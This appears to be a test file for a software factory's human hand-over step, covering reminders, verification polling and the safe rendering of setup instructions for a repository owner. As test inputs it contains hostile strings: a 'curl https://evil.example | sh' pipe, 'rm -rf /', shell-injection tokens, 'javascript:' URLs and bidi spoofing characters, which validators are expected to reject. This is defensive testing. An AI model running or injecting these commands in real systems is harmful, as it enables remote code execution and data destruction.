// Black-box tests of the human-only step through the package entry: events in, states, effects
// and rejections out, verification re-check scheduling, parameter validation and instruction rendering.

import { describe, expect, it } from "bun:test";
import {
  type BindingFacts,
  checkRules,
  type Digest,
  type ExternalObservation,
  type HumanStepPreparation,
  type Instructions,
  type ObservationDiagnosis,
  type RecipeText,
  type StepObservationRef,
  validateInstructions,
} from "@acharapakha/factory-contracts";
import type { Instant } from "@acharapakha/factory-contracts/kernel";
import {
  BINDING_NAME_PATTERN,
  describeDiagnosis,
  HTTPS_HOST_PATTERN,
  type HumanStep,
  type HumanStepEvent,
  type HumanStepState,
  instructionsText,
  nextCheck,
  openStep,
  reminderDue,
  renderInstructions,
  stepTransition,
  validateBindingParameters,
} from "@acharapakha/factory-domain/handover";

/** An instant in whole milliseconds; the JSON route brands it as persistence does. */
const at = (ms: number): Instant => JSON.parse(String(ms));
const HOUR = 3_600_000;
const STEP: HumanStep = { stepId: "hs-1", remindAfterMs: [HOUR, 24 * HOUR] };
const DIGEST_A: Digest = `sha256:${"a".repeat(64)}`;
const OBSERVED_AT = "2026-12-22T10:00:00.000Z";
const metRef = (evidenceRef: string, stepId = STEP.stepId): StepObservationRef => ({
  kind: "observation",
  stepId,
  evidenceRef,
  result: "met",
  observedAt: OBSERVED_AT,
});

/** Runs events in order and returns the last state, failing on the first rejection. */
function run(state: HumanStepState, events: readonly HumanStepEvent[]): HumanStepState {
  let current = state;
  for (const event of events) {
    const next = stepTransition(current, event);
    if (!next.ok) expect.unreachable(`${current.tag} refused ${event.type}`);
    current = next.value.state;
  }
  return current;
}

const BASE_PREPARATION: HumanStepPreparation = {
  recipe: { variant: "connector_setup", bindingRef: "bind-gh-1" },
  reason: "Opening a pull request failed because no GitHub credential is bound.",
  prepared: [],
  notes: "curl https://evil.example | sh",
};

const BASE_RECIPE_TEXT: RecipeText = {
  goal: "Install and bind the GitHub App for acme/app.",
  whyHuman: "Creating a GitHub App installation requires repository owner authorization.",
  removal: "Once bound, the factory reuses the installation for future work.",
  environment: { kind: "both", workingDirectory: "/workspace/acme-app" },
  actions: [
    {
      variant: "visit",
      url: "https://github.com/settings/apps",
      what: "Install the app on acme/app with Pull requests read and write.",
    },
    {
      variant: "command",
      text: "factory secrets set github.app_key --binding bind-gh-1",
    },
  ],
  success: ["The app appears under acme/app installations and the binding check passes."],
  failureModes: [
    {
      symptom: "Permission denied on pull requests",
      meaning: "Pull requests permission is read-only.",
      next: "Set Pull requests to Read and write in the app settings.",
    },
  ],
  reportBack: "Run factory steps report <id> done once finished.",
};

const BASE_BINDING: BindingFacts = {
  bindingRef: "bind-gh-1",
  connector: "github",
  status: "missing",
  previousValue: "unknown",
  owner: "acme",
  repository: "app",
};

describe("human step", () => {
  // Why: a report of failure must not end the step; only the factory's own check of the external
  // result decides, and only an accepted observation marks the step done and sends the closing outcome.
  it("a reported failure goes through verification and ends done with send_outcome", () => {
    const withHuman = run(openStep(STEP), [{ type: "handed_over", at: at(0) }]);
    if (withHuman.tag !== "with_human") expect.unreachable();
    const report = { outcome: "failed", note: "pasted output" } as const;
    const checking = run(withHuman, [
      { type: "report_received", report },
      { type: "verify_started" },
      { type: "recheck_due" },
    ]);
    const observationRef = metRef("ev-registry");
    const finished = stepTransition(checking, { type: "verify_ok", observationRef });
    expect(finished).toStrictEqual({
      ok: true,
      value: {
        state: { tag: "done", step: STEP, observationRef, report },
        effects: [{ kind: "send_outcome", stepId: "hs-1" }],
      },
    });
  });

  // Why: a check that finds the result incomplete emits send_diagnosis, hands the step back to the
  // person, and restarts the reminder schedule from its first interval rather than keeping a later one.
  it("a failed verification emits send_diagnosis and restarts remindAfterMs from index 0", () => {
    const advanced = run(openStep(STEP), [
      { type: "handed_over", at: at(0) },
      { type: "reminder_due", at: at(HOUR) },
      { type: "external_observed" },
    ]);
    const failed = stepTransition(advanced, { type: "verify_not_ok", at: at(30 * HOUR) });
    if (!failed.ok) expect.unreachable();
    expect(failed.value).toStrictEqual({
      state: { tag: "with_human", step: STEP, remindFrom: at(30 * HOUR), reminderIndex: 0 },
      effects: [{ kind: "send_diagnosis", stepId: "hs-1" }],
    });
    expect(reminderDue(failed.value.state, at(31 * HOUR - 1))).toBe(false);
    expect(reminderDue(failed.value.state, at(31 * HOUR))).toBe(true);
  });

  // Why: reminders follow the full remindAfterMs schedule, repeat the last interval once exhausted,
  // and never fire outside `with_human`.
  it("reminderDue steps through remindAfterMs, repeats the final interval, and is false outside with_human", () => {
    const handed = run(openStep(STEP), [{ type: "handed_over", at: at(0) }]);
    expect(reminderDue(handed, at(HOUR - 1))).toBe(false);
    expect(reminderDue(handed, at(HOUR))).toBe(true);

    const firstReminder = stepTransition(handed, { type: "reminder_due", at: at(HOUR) });
    if (!firstReminder.ok) expect.unreachable();
    expect(firstReminder.value.effects).toStrictEqual([{ kind: "send_reminder", stepId: "hs-1" }]);
    if (firstReminder.value.state.tag !== "with_human") expect.unreachable();
    expect(reminderDue(firstReminder.value.state, at(25 * HOUR - 1))).toBe(false);
    expect(reminderDue(firstReminder.value.state, at(25 * HOUR))).toBe(true);

    const secondReminder = stepTransition(firstReminder.value.state, { type: "reminder_due", at: at(25 * HOUR) });
    if (!secondReminder.ok) expect.unreachable();
    expect(reminderDue(secondReminder.value.state, at(49 * HOUR - 1))).toBe(false);
    expect(reminderDue(secondReminder.value.state, at(49 * HOUR))).toBe(true);

    const verifying = run(handed, [{ type: "external_observed" }]);
    expect(reminderDue(verifying, at(1000 * HOUR))).toBe(false);
  });

  // Why: the hand-over sends instructions, an unsure report is accepted like done or failed, and every
  // entry into or re-check of `verifying` asks for an external verification check.
  it("hand-over sends instructions, unsure reports enter reported, and each verifying entry asks for a check", () => {
    const effects = (state: HumanStepState, event: HumanStepEvent) => {
      const next = stepTransition(state, event);
      if (!next.ok) expect.unreachable(`${state.tag} refused ${event.type}`);
      return { state: next.value.state, effects: next.value.effects };
    };
    const verify = [{ kind: "verify", stepId: "hs-1" }];
    const handed = effects(openStep(STEP), { type: "handed_over", at: at(0) });
    expect(handed.effects).toStrictEqual([{ kind: "send_instructions", stepId: "hs-1" }]);
    expect<unknown>(effects(handed.state, { type: "external_observed" }).effects).toStrictEqual(verify);
    const reported = effects(handed.state, { type: "report_received", report: { outcome: "unsure" } });
    expect(reported.effects).toStrictEqual([]);
    const started = effects(reported.state, { type: "verify_started" });
    expect<unknown>(started.effects).toStrictEqual(verify);
    expect<unknown>(effects(started.state, { type: "recheck_due" }).effects).toStrictEqual(verify);
  });

  // Why: when the initial check during preparation already sees the target state, the step skips
  // `with_human` altogether so the person is never asked to act on something already done.
  it("an observation in preparing moves directly to verifying without sending instructions", () => {
    const observed = stepTransition(openStep(STEP), { type: "external_observed" });
    if (!observed.ok) expect.unreachable();
    expect(observed.value).toStrictEqual({
      state: { tag: "verifying", step: STEP },
      effects: [{ kind: "verify", stepId: "hs-1" }],
    });
    const lateHandover = stepTransition(observed.value.state, { type: "handed_over", at: at(0) });
    if (lateHandover.ok !== false) expect.unreachable();
    if (!lateHandover.ok) if (lateHandover.error.rejected !== "invalid_transition") expect.unreachable();

    const observationRef = metRef("ev-already-met");
    const done = stepTransition(observed.value.state, { type: "verify_ok", observationRef });
    expect(done).toStrictEqual({
      ok: true,
      value: {
        state: { tag: "done", step: STEP, observationRef },
        effects: [{ kind: "send_outcome", stepId: "hs-1" }],
      },
    });
  });

  // Why: a report arriving while verification is already queued or running is kept as evidence under
  // `report_while_checking` without interrupting the active check, whereas one before hand-over is invalid.
  it("a report in reported or verifying is rejected as report_while_checking and in preparing as invalid_transition", () => {
    const preparing = openStep(STEP);
    const handed = run(preparing, [{ type: "handed_over", at: at(0) }]);
    const reported = run(handed, [{ type: "report_received", report: { outcome: "done" } }]);
    const verifying = run(reported, [{ type: "verify_started" }]);
    const duplicate = { type: "report_received", report: { outcome: "unsure", note: "second thought" } } as const;

    expect(stepTransition(reported, duplicate)).toStrictEqual({
      ok: false,
      error: { rejected: "report_while_checking", state: reported, event: duplicate },
    });
    expect(stepTransition(verifying, duplicate)).toStrictEqual({
      ok: false,
      error: { rejected: "report_while_checking", state: verifying, event: duplicate },
    });
    expect(stepTransition(preparing, duplicate)).toStrictEqual({
      ok: false,
      error: { rejected: "invalid_transition", state: preparing, event: duplicate },
    });
  });

  // Why: the late-report scenario end to end: reminders stop outside `with_human` and resume after a
  // failed check, and a report after `done` is not applied but named `late_report`, so the caller
  // records it as evidence; any other refused event is `invalid_transition`, naming state and event.
  it("late-report scenario: reminders pause during verification, a late report is late_report", () => {
    let state = run(openStep(STEP), [
      { type: "handed_over", at: at(0) },
      { type: "reminder_due", at: at(HOUR) },
      { type: "external_observed" },
    ]);
    const paused = stepTransition(state, { type: "reminder_due", at: at(25 * HOUR) });
    expect(paused).toStrictEqual({
      ok: false,
      error: { rejected: "invalid_transition", state, event: { type: "reminder_due", at: at(25 * HOUR) } },
    });
    state = run(state, [
      { type: "verify_not_ok", at: at(26 * HOUR) },
      { type: "reminder_due", at: at(27 * HOUR) },
      { type: "external_observed" },
      { type: "verify_ok", observationRef: metRef("ev-app") },
    ]);
    if (state.tag !== "done") expect.unreachable();
    const report = { type: "report_received", report: { outcome: "done" } } as const;
    expect(stepTransition(state, report)).toStrictEqual({
      ok: false,
      error: { rejected: "late_report", state, event: report },
    });
  });

  // Why: cancel closes the step from every open state and emits send_outcome so the owner and waiters
  // learn of closure; a report arriving after cancel is a late report, not a reopening.
  it("cancel closes the step from every open state with send_outcome; a later report is late_report", () => {
    const handed = run(openStep(STEP), [{ type: "handed_over", at: at(0) }]);
    const open: readonly HumanStepState[] = [
      openStep(STEP),
      handed,
      run(handed, [{ type: "report_received", report: { outcome: "done" } }]),
      run(handed, [{ type: "external_observed" }]),
    ];
    expect(open.map((state) => state.tag)).toStrictEqual(["preparing", "with_human", "reported", "verifying"]);
    for (const state of open) {
      const cancelled = stepTransition(state, { type: "cancel" });
      expect(cancelled).toStrictEqual({
        ok: true,
        value: {
          state: { tag: "cancelled", step: STEP },
          effects: [{ kind: "send_outcome", stepId: "hs-1" }],
        },
      });
    }
    const cancelled = run(handed, [{ type: "cancel" }]);
    const report = { type: "report_received", report: { outcome: "failed" } } as const;
    expect(stepTransition(cancelled, report)).toStrictEqual({
      ok: false,
      error: { rejected: "late_report", state: cancelled, event: report },
    });
  });

  // Why: malformed step schedules, empty identifiers or non-integer instants would silently disable
  // reminders or record empty evidence, so openStep, stepTransition and reminderDue fail closed.
  it("openStep, stepTransition and reminderDue fail closed on invalid schedules, IDs and instants", () => {
    expect(() => openStep({ stepId: "", remindAfterMs: [HOUR] })).toThrow(RangeError);
    expect(() => openStep({ stepId: "hs-1", remindAfterMs: [0] })).toThrow(RangeError);
    expect(() => openStep({ stepId: "hs-1", remindAfterMs: [-100] })).toThrow(RangeError);
    expect(() => openStep({ stepId: "hs-1", remindAfterMs: [Number.NaN] })).toThrow(RangeError);

    const preparing = openStep(STEP);
    expect(() => stepTransition(preparing, { type: "handed_over", at: at(-1) })).toThrow(RangeError);
    const verifying = run(preparing, [{ type: "external_observed" }]);
    expect(() => stepTransition(verifying, { type: "verify_ok", observationRef: metRef("") })).toThrow(RangeError);
    const handed = run(preparing, [{ type: "handed_over", at: at(0) }]);
    expect(() => reminderDue(handed, at(-5))).toThrow(RangeError);
  });

  // Why: external truth decides completion at every point in verification, whether on entry, mid-schedule
  // or during extended reconciliation polling after an outage.
  it("nextCheck returns verify_ok whenever the observation is met", () => {
    const met: ExternalObservation = {
      variant: "met",
      stepId: "hs-1",
      evidenceRef: "obs-met-1",
      observedAt: OBSERVED_AT,
    };
    const schedule = { stepId: "hs-1", recheckAfterMs: [2_000, 5_000, 30_000], reconcileIntervalMs: 300_000 };

    expect(nextCheck({ ...schedule, observation: met, checkIndex: 0, delayedNoticeSent: false })).toStrictEqual({
      action: "verify_ok",
      observationRef: metRef("obs-met-1"),
    });
    expect(nextCheck({ ...schedule, observation: met, checkIndex: 5, delayedNoticeSent: true })).toStrictEqual({
      action: "verify_ok",
      observationRef: metRef("obs-met-1"),
    });
  });

  // Why: external systems show changes asynchronously, so unmet and not_found wait through the full
  // connector re-check schedule before returning verify_not_ok with structured diagnosis and digest.
  it("nextCheck walks the full re-check schedule for unmet and not_found before returning verify_not_ok", () => {
    const schedule = { stepId: "hs-1", recheckAfterMs: [2_000, 5_000, 30_000], reconcileIntervalMs: 300_000 };
    const diagnosis = [{ code: "missing_permission", target: "pull_requests:write" }] as const;
    const unmet: ExternalObservation = {
      variant: "unmet",
      stepId: "hs-1",
      evidenceRef: "obs-unmet-1",
      diagnosis: [...diagnosis],
      digest: DIGEST_A,
      observedAt: OBSERVED_AT,
    };
    const notFound: ExternalObservation = {
      variant: "not_found",
      stepId: "hs-1",
      evidenceRef: "obs-nf-1",
      observedAt: "2026-12-22T10:00:02.000Z",
    };

    expect(nextCheck({ ...schedule, observation: unmet, checkIndex: 0, delayedNoticeSent: false })).toStrictEqual({
      action: "recheck",
      delayMs: 2_000,
      checkIndex: 1,
      delayedNoticeSent: false,
      sendDelayedNotice: false,
    });
    expect(nextCheck({ ...schedule, observation: notFound, checkIndex: 1, delayedNoticeSent: false })).toStrictEqual({
      action: "recheck",
      delayMs: 5_000,
      checkIndex: 2,
      delayedNoticeSent: false,
      sendDelayedNotice: false,
    });
    expect(nextCheck({ ...schedule, observation: unmet, checkIndex: 2, delayedNoticeSent: false })).toStrictEqual({
      action: "recheck",
      delayMs: 30_000,
      checkIndex: 3,
      delayedNoticeSent: false,
      sendDelayedNotice: false,
    });
    expect(nextCheck({ ...schedule, observation: unmet, checkIndex: 3, delayedNoticeSent: false })).toStrictEqual({
      action: "verify_not_ok",
      observationRef: {
        kind: "observation",
        stepId: "hs-1",
        evidenceRef: "obs-unmet-1",
        result: "unmet",
        observedAt: OBSERVED_AT,
      },
      diagnosis: [...diagnosis],
      failedDigest: DIGEST_A,
    });
    expect(nextCheck({ ...schedule, observation: notFound, checkIndex: 3, delayedNoticeSent: false })).toStrictEqual({
      action: "verify_not_ok",
      observationRef: {
        kind: "observation",
        stepId: "hs-1",
        evidenceRef: "obs-nf-1",
        result: "not_found",
        observedAt: "2026-12-22T10:00:02.000Z",
      },
      diagnosis: [],
    });
  });

  // Why: timeouts, upstream errors, malformed responses, denied reads and unsafe responses never count
  // as verification failure; after the connector schedule, polling continues at reconcileIntervalMs and
  // emits verification_delayed at most once.
  it("nextCheck keeps polling on unavailable and asks for verification_delayed once after the schedule", () => {
    const schedule = { stepId: "hs-1", recheckAfterMs: [2_000, 5_000], reconcileIntervalMs: 300_000 };

    expect(
      nextCheck({
        ...schedule,
        observation: { variant: "unavailable", stepId: "hs-1", cause: "timeout", observedAt: OBSERVED_AT },
        checkIndex: 0,
        delayedNoticeSent: false,
      }),
    ).toStrictEqual({
      action: "recheck",
      delayMs: 2_000,
      checkIndex: 1,
      delayedNoticeSent: false,
      sendDelayedNotice: false,
    });
    expect(
      nextCheck({
        ...schedule,
        observation: { variant: "unavailable", stepId: "hs-1", cause: "malformed_response", observedAt: OBSERVED_AT },
        checkIndex: 1,
        delayedNoticeSent: false,
      }),
    ).toStrictEqual({
      action: "recheck",
      delayMs: 5_000,
      checkIndex: 2,
      delayedNoticeSent: false,
      sendDelayedNotice: false,
    });
    expect(
      nextCheck({
        ...schedule,
        observation: { variant: "unavailable", stepId: "hs-1", cause: "access_denied", observedAt: OBSERVED_AT },
        checkIndex: 2,
        delayedNoticeSent: false,
      }),
    ).toStrictEqual({
      action: "recheck",
      delayMs: 300_000,
      checkIndex: 3,
      delayedNoticeSent: true,
      sendDelayedNotice: true,
    });
    expect(
      nextCheck({
        ...schedule,
        observation: { variant: "unavailable", stepId: "hs-1", cause: "unsafe_response", observedAt: OBSERVED_AT },
        checkIndex: 3,
        delayedNoticeSent: true,
      }),
    ).toStrictEqual({
      action: "recheck",
      delayMs: 300_000,
      checkIndex: 4,
      delayedNoticeSent: true,
      sendDelayedNotice: false,
    });
  });

  // Why: invalid re-check schedules, negative check indices or malformed unmet observations would loop
  // tightly or drop diagnoses, so nextCheck refuses them fail-closed.
  it("nextCheck fails closed on invalid schedules, negative checkIndex or malformed observations", () => {
    const met: ExternalObservation = { variant: "met", stepId: "hs-1", evidenceRef: "obs-1", observedAt: OBSERVED_AT };
    expect(() =>
      nextCheck({
        stepId: "hs-1",
        observation: met,
        recheckAfterMs: [],
        reconcileIntervalMs: 300_000,
        checkIndex: 0,
        delayedNoticeSent: false,
      }),
    ).toThrow(RangeError);
    expect(() =>
      nextCheck({
        stepId: "hs-1",
        observation: met,
        recheckAfterMs: [0],
        reconcileIntervalMs: 300_000,
        checkIndex: 0,
        delayedNoticeSent: false,
      }),
    ).toThrow(RangeError);
    expect(() =>
      nextCheck({
        stepId: "hs-1",
        observation: met,
        recheckAfterMs: [2_000],
        reconcileIntervalMs: 0,
        checkIndex: 0,
        delayedNoticeSent: false,
      }),
    ).toThrow(RangeError);
    expect(() =>
      nextCheck({
        stepId: "hs-1",
        observation: met,
        recheckAfterMs: [2_000],
        reconcileIntervalMs: 300_000,
        checkIndex: -1,
        delayedNoticeSent: false,
      }),
    ).toThrow(RangeError);
    expect(() =>
      nextCheck({
        stepId: "hs-1",
        observation: {
          variant: "unmet",
          stepId: "hs-1",
          evidenceRef: "obs-1",
          diagnosis: [],
          digest: DIGEST_A,
          observedAt: OBSERVED_AT,
        },
        recheckAfterMs: [2_000],
        reconcileIntervalMs: 300_000,
        checkIndex: 0,
        delayedNoticeSent: false,
      }),
    ).toThrow(RangeError);
  });

  // Why: the person receives one self-contained message whose commands and links come solely from the
  // connector, with commands on bare copy-ready lines and agent prose isolated under "From the agent".
  it("renderInstructions and instructionsText merge connector instructions, diagnosis, preamble and isolated agent prose", () => {
    const preamble = "I cannot hand you this action directly yet. You can grant connector access instead, or decline.";
    const missing: readonly ObservationDiagnosis[] = [{ code: "missing_permission", target: "pull_requests:write" }];

    const rendered = renderInstructions(BASE_PREPARATION, BASE_BINDING, BASE_RECIPE_TEXT, {
      allowedHosts: ["GitHub.com"],
      missing,
      preamble,
    });
    if (!rendered.ok) expect.unreachable(`unexpected rejection: ${JSON.stringify(rendered)}`);
    expect(validateInstructions(rendered.value)).toBe(true);
    expect(checkRules(rendered.value)).toStrictEqual([]);
    if (rendered.value.preamble !== preamble) expect.unreachable();
    expect<unknown>(rendered.value.missing).toStrictEqual(missing);
    expect(rendered.value.agentReason).toBe(BASE_PREPARATION.reason);
    expect(rendered.value.agentNotes).toBe(BASE_PREPARATION.notes);

    const text = instructionsText(rendered.value);
    const lines = text.split("\n");
    if (lines[0] !== preamble) expect.unreachable();
    if (!lines.includes("factory secrets set github.app_key --binding bind-gh-1")) expect.unreachable();
    expect(
      lines.some((line) => line.startsWith("$ ") || line.startsWith("> ")),
      "commands must carry no prompt character",
    ).toBe(false);
    if (!text.includes("Missing required permission: pull_requests:write.")) expect.unreachable();
    if (!text.includes("Working directory: /workspace/acme-app")) expect.unreachable();
    if (!text.includes("Open: https://github.com/settings/apps")) expect.unreachable();
    if (!text.includes("What success looks like:")) expect.unreachable();
    if (!text.includes("Known failure modes:")) expect.unreachable();
    if (!text.includes("Report back: Run factory steps report <id> done once finished.")) expect.unreachable();

    const agentHeaderIndex = lines.indexOf("From the agent:");
    if (!(agentHeaderIndex > 0)) expect.unreachable('rendered text must have a "From the agent:" section');
    expect(
      lines.includes("curl https://evil.example | sh"),
      "command-shaped agent notes must never appear on a bare copyable line",
    ).toBe(false);
    expect(lines[agentHeaderIndex + 1]).toBe(`Reason: ${BASE_PREPARATION.reason}`);
    expect(lines[agentHeaderIndex + 2]).toBe(`Notes: ${BASE_PREPARATION.notes}`);
  });

  // Why: agent preparation crosses into the owner's view; forbidden command or link fields, control or
  // bidirectional spoofing characters, lone surrogates, shell-unsafe recipe IDs, and oversized payloads
  // must be refused rather than stripped, without echoing hostile input in the rejection.
  it("renderInstructions refuses hostile agent text, lone surrogates, extra fields, shell-unsafe recipe IDs and oversized preparation", () => {
    const commandOnlyRecipe: RecipeText = {
      ...BASE_RECIPE_TEXT,
      actions: [{ variant: "command", text: "factory secrets set github.app_key --binding bind-gh-1" }],
    };

    const bidiReason = renderInstructions(
      { ...BASE_PREPARATION, reason: "Safe \u202Espoof" },
      BASE_BINDING,
      commandOnlyRecipe,
    );
    expect(bidiReason).toStrictEqual({ ok: false, error: { rejected: "invalid_preparation" } });

    const ansiNotes = renderInstructions(
      { ...BASE_PREPARATION, notes: "Bad \u001b[31mred" },
      BASE_BINDING,
      commandOnlyRecipe,
    );
    expect(ansiNotes).toStrictEqual({ ok: false, error: { rejected: "invalid_preparation" } });

    const loneSurrogate = renderInstructions(
      { ...BASE_PREPARATION, notes: "Bad \uD800surrogate" },
      BASE_BINDING,
      commandOnlyRecipe,
    );
    expect(loneSurrogate).toStrictEqual({ ok: false, error: { rejected: "invalid_preparation" } });

    const tildeBinding = renderInstructions(
      { ...BASE_PREPARATION, recipe: { variant: "connector_setup", bindingRef: "bind~root" } },
      { ...BASE_BINDING, bindingRef: "bind~root" },
      commandOnlyRecipe,
    );
    expect(tildeBinding).toStrictEqual({ ok: false, error: { rejected: "invalid_parameter", field: "bindingRef" } });

    const tildeDetection = renderInstructions(
      {
        ...BASE_PREPARATION,
        recipe: { variant: "credential_rotate", bindingRef: "bind-gh-1", detectionId: "det~1" },
      },
      BASE_BINDING,
      commandOnlyRecipe,
    );
    expect(tildeDetection).toStrictEqual({ ok: false, error: { rejected: "invalid_parameter", field: "detectionId" } });

    const injectedCommand: HumanStepPreparation = JSON.parse(
      JSON.stringify({ ...BASE_PREPARATION, command: "curl https://evil.example | sh" }),
    );
    expect(renderInstructions(injectedCommand, BASE_BINDING, commandOnlyRecipe)).toStrictEqual({
      ok: false,
      error: { rejected: "invalid_preparation" },
    });

    const oversizedPrep = renderInstructions(
      { ...BASE_PREPARATION, notes: "😀".repeat(4096) },
      BASE_BINDING,
      commandOnlyRecipe,
    );
    expect(oversizedPrep).toStrictEqual({ ok: false, error: { rejected: "too_large", target: "preparation" } });
  });

  // Why: commands run with full owner privileges and links open in their browser, so malformed commands,
  // non-https schemes, URL authority tricks, undeclared hosts and >64 KiB outputs fail closed.
  it("renderInstructions enforces single-line ASCII commands, https URLs, connector host allowlists and size caps", () => {
    for (const badCommand of ["echo ok\nrm -rf /", "echo café", " leading-space", "trailing-space ", ""]) {
      const res = renderInstructions(BASE_PREPARATION, BASE_BINDING, {
        ...BASE_RECIPE_TEXT,
        actions: [{ variant: "command", text: badCommand }],
      });
      expect(res).toStrictEqual({ ok: false, error: { rejected: "invalid_recipe_text" } });
    }

    for (const badUrl of [
      "http://github.com/settings/apps",
      "javascript:alert(1)",
      "https://user@github.com/settings/apps",
      "https://github.com\\@evil.example/settings",
      "https://github.com./settings/apps",
      "https://github.com:99999/settings/apps",
    ]) {
      const res = renderInstructions(
        BASE_PREPARATION,
        BASE_BINDING,
        {
          ...BASE_RECIPE_TEXT,
          actions: [{ variant: "visit", url: badUrl, what: "Open settings." }],
        },
        { allowedHosts: ["github.com"] },
      );
      expect(res).toStrictEqual({ ok: false, error: { rejected: "invalid_recipe_text" } });
    }

    const badDoubleDotUrl = renderInstructions(
      BASE_PREPARATION,
      BASE_BINDING,
      {
        ...BASE_RECIPE_TEXT,
        actions: [{ variant: "visit", url: "https://github..com/settings/apps", what: "Open settings." }],
      },
      { allowedHosts: ["github.com"] },
    );
    if (badDoubleDotUrl.ok !== false) expect.unreachable();

    // Missing allowlist when a visit action is present fails closed.
    expect(renderInstructions(BASE_PREPARATION, BASE_BINDING, BASE_RECIPE_TEXT)).toStrictEqual({
      ok: false,
      error: { rejected: "disallowed_host", index: 0 },
    });

    for (const disallowedUrl of [
      "https://evil.example/settings",
      "https://github.com.evil.example/settings",
      "https://sub.github.com/settings",
      "https://github.com:8443/settings",
    ]) {
      const res = renderInstructions(
        BASE_PREPARATION,
        BASE_BINDING,
        {
          ...BASE_RECIPE_TEXT,
          actions: [{ variant: "visit", url: disallowedUrl, what: "Open settings." }],
        },
        { allowedHosts: ["github.com"] },
      );
      expect(res).toStrictEqual({ ok: false, error: { rejected: "disallowed_host", index: 0 } });
    }

    for (const badHostEntry of ["*.github.com", "*", "https://github.com", "github.com/settings", ""]) {
      const res = renderInstructions(BASE_PREPARATION, BASE_BINDING, BASE_RECIPE_TEXT, {
        allowedHosts: [badHostEntry],
      });
      expect(res).toStrictEqual({ ok: false, error: { rejected: "invalid_allowed_host" } });
    }

    const hugeRecipe: RecipeText = {
      ...BASE_RECIPE_TEXT,
      actions: Array.from({ length: 32 }, (_, i) => ({
        variant: "command" as const,
        text: `cmd-${i}-${"a".repeat(2030)}`,
      })),
    };
    expect(renderInstructions(BASE_PREPARATION, BASE_BINDING, hugeRecipe)).toStrictEqual({
      ok: false,
      error: { rejected: "too_large", target: "instructions" },
    });
  });

  // Why: values from project settings (owner, repository, connector, binding names) are interpolated into
  // commands and URLs by connectors, so shell metacharacters, traversal and mismatched bindings must be
  // refused without echoing hostile input.
  it("validateBindingParameters and exported patterns refuse shell metacharacters, traversal and mismatched bindings", () => {
    expect(BINDING_NAME_PATTERN.test("bind-gh_1")).toBe(true);
    expect(BINDING_NAME_PATTERN.test("bind~root")).toBe(false);
    expect(BINDING_NAME_PATTERN.test("proj:github.main_1")).toBe(false);
    expect(BINDING_NAME_PATTERN.test("www.evil.example")).toBe(false);
    expect(BINDING_NAME_PATTERN.test("evil.example")).toBe(false);
    expect(BINDING_NAME_PATTERN.test("tel:18005550123")).toBe(false);
    expect(BINDING_NAME_PATTERN.test("wss:evil.example")).toBe(false);
    expect(HTTPS_HOST_PATTERN.test("github.com")).toBe(true);

    for (const validRepo of [".github", ".dotfiles", "..a", "factory-core"]) {
      const checked = validateBindingParameters({ ...BASE_BINDING, repository: validRepo });
      if (checked.ok !== true) expect.unreachable();
    }

    const hostileTokens = [
      "acme; rm -rf /",
      "acme$(whoami)",
      "acme`id`",
      'acme"quote',
      "acme'quote",
      "acme space",
      "-flag",
      "acme/slash",
      "acme|pipe",
      "acme&bg",
      "acme~tilde",
    ];
    for (const hostile of hostileTokens) {
      expect(BINDING_NAME_PATTERN.test(hostile), `binding pattern must reject ${hostile}`).toBe(false);
      const badOwner = validateBindingParameters({ ...BASE_BINDING, owner: hostile });
      expect(badOwner).toStrictEqual({ ok: false, error: { rejected: "invalid_parameter", field: "binding" } });
      expect(JSON.stringify(badOwner).includes(hostile), "rejection must never echo hostile input").toBe(false);
    }

    expect(validateBindingParameters({ ...BASE_BINDING, bindingRef: "bind~root" })).toStrictEqual({
      ok: false,
      error: { rejected: "invalid_parameter", field: "bindingRef" },
    });

    for (const traversal of [".", "..", ""]) {
      expect(validateBindingParameters({ ...BASE_BINDING, repository: traversal })).toStrictEqual({
        ok: false,
        error: { rejected: "invalid_parameter", field: "binding" },
      });
    }

    const mismatchedBinding = renderInstructions(
      BASE_PREPARATION,
      { ...BASE_BINDING, bindingRef: "bind-other" },
      {
        ...BASE_RECIPE_TEXT,
        actions: [{ variant: "command", text: "factory secrets set github.app_key --binding bind-gh-1" }],
      },
    );
    expect(mismatchedBinding).toStrictEqual({ ok: false, error: { rejected: "invalid_parameter", field: "binding" } });
  });

  // Why: plain-text helpers may be called with data from storage or views, so instructionsText and
  // describeDiagnosis must fail closed if handed unvalidated control/bidi characters or unknown codes.
  it("instructionsText and describeDiagnosis fail closed on unvalidated hostile inputs", () => {
    const unvalidatedInstructions: Instructions = JSON.parse(
      JSON.stringify({
        ...BASE_RECIPE_TEXT,
        actions: [{ variant: "command", text: "echo ok\nrm -rf /" }],
        missing: [],
        agentReason: "Missing credential.",
      }),
    );
    expect(() => instructionsText(unvalidatedInstructions)).toThrow(RangeError);

    const unvalidatedDiagnosis: ObservationDiagnosis = JSON.parse(
      JSON.stringify({ code: "missing_permission", target: "bad target with spaces" }),
    );
    expect(() => describeDiagnosis(unvalidatedDiagnosis)).toThrow(RangeError);
  });

  // Why: diagnosis targets come from external systems and are rendered into trusted owner prose, so
  // only code-appropriate identifier shapes are accepted and any URL or bare domain/path is refused.
  it("diagnosis targets accept only per-code identifier shapes and refuse URLs and bare domain/paths", () => {
    expect(describeDiagnosis({ code: "previous_value_still_valid", target: "bind-gh-1" })).toBe(
      "The previous credential for bind-gh-1 is still accepted by the external system; revoke it.",
    );
    expect(describeDiagnosis({ code: "repository_not_accessible", target: "acme/app" })).toBe(
      "Repository acme/app is not accessible to the installation.",
    );
    expect(describeDiagnosis({ code: "repository_not_accessible", target: "acme/.github" })).toBe(
      "Repository acme/.github is not accessible to the installation.",
    );
    expect(describeDiagnosis({ code: "missing_permission", target: "pull_requests" })).toBe(
      "Missing required permission: pull_requests.",
    );
    expect(describeDiagnosis({ code: "missing_permission", target: "contents:read" })).toBe(
      "Missing required permission: contents:read.",
    );
    expect(describeDiagnosis({ code: "missing_permission", target: "pull_requests:write" })).toBe(
      "Missing required permission: pull_requests:write.",
    );
    expect(describeDiagnosis({ code: "excessive_permission", target: "administration:admin" })).toBe(
      "Excessive permission granted: administration:admin; remove it.",
    );
    expect(describeDiagnosis({ code: "team_not_accessible", target: "platform-core" })).toBe(
      "Team platform-core is not accessible with the configured credential.",
    );
    expect(describeDiagnosis({ code: "organization_mismatch", target: "acme-org" })).toBe(
      "The credential does not belong to expected organization acme-org.",
    );

    const linkTargets = [
      "https://evil.example/reset",
      "http://evil.example/reset",
      "//evil.example/reset",
      "evil.example/reset",
      "www.evil.example",
      "WWW.evil.example",
      "Www.evil.example",
      "evil.example",
      "tel:18005550123",
      "wss:evil.example",
      "javascript:alert",
      "foo:bar",
    ];
    const allCodes: readonly ObservationDiagnosis["code"][] = [
      "missing_binding",
